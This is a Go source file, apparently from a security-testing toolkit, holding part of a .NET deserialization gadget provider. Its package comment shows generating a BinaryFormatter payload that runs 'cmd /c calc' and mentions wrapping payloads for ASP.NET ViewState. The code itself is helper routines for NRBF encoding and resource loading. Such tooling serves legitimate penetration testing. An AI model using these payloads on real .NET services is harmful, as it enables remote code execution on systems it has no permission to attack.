/*
Package dotnet contains the .NET deserialization gadget provider.

Payloads are assembled from a declarative plan archive (static/plans.json):
NRBF records, identifiers, templates and fixed protocol constants live in the
XOR-encoded static resources, while this package only implements the generic
record encoder and composition primitives.

Calling a gadget goes through the shared gadget.Provider interface:

	payload, err := dotnet.NewProvider().Generate(chainName, &gadget.Request{
		Program: "cmd", ProgramArg: "/c calc", Formatter: dotnet.BinaryFormatter,
	})

The canonical chain names, aliases and legacy Create<Name> spellings are
resolved from static/chains.json to an opaque plan ID; chainName above may be
any canonical name, alias or Create<Name> spelling.

Targets using ASP.NET ViewState Protect additionally require the encryption key
material and context; see WrapViewState, Protect and DeriveKeys.

The package additionally provides the low-level NRBF records for callers that
need to build custom payloads: a serialization stream is a sequence of records
(SerializationHeaderRecord, BinaryLibraryRecord,
ClassWithMembersAndTypesRecord, ...) followed by MessageEnd.
*/
package dotnet

import (
	"encoding/xml"
	"fmt"
	"math/rand"
	"path"

	"github.com/yaklang/yaklang/common/utils"
)

// ReadGadget reads a gadget chain file by gadget name and formatter.
func ReadGadget(gadgetName, formatter string) ([]byte, error) {
	gadget, err := readResource(path.Join("data", formatter, gadgetName+".bin"))
	if err != nil {
		return nil, fmt.Errorf("dotnet.ReadGadget: %w", err)
	}

	return gadget, nil
}

func lengthPrefixedString(input string) string {
	prefix := string(Write7BitEncodedInt(len(input)))

	return prefix + input
}

// https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nrbf/10b218f5-9b2b-4947-b4b7-07725a2c8127
// https://referencesource.microsoft.com/#mscorlib/system/io/binarywriter.cs,2daa1d14ff1877bd
func Write7BitEncodedInt(value int) []byte {
	var (
		bs []byte
		v  = uint(value)
	)

	for v >= 0x80 {
		bs = append(bs, byte(v|0x80))
		v >>= 7
	}

	bs = append(bs, byte(v))

	return bs
}

// IsValidXML reports whether data is well-formed XML.
func IsValidXML(data []byte) bool {
	return xml.Unmarshal(data, new(any)) == nil
}

// randomLettersRange returns a random ASCII letter string whose length is in [min,max].
func randomLettersRange(minLen, maxLen int) string {
	if maxLen <= minLen {
		return utils.RandStringBytes(minLen)
	}

	return utils.RandStringBytes(minLen + rand.Intn(maxLen-minLen+1))
}

// planRandomLetters is the bounded randomness primitive available to plans.
// Tests may substitute it to make otherwise-random payload identifiers
// reproducible.
var planRandomLetters = randomLettersRange
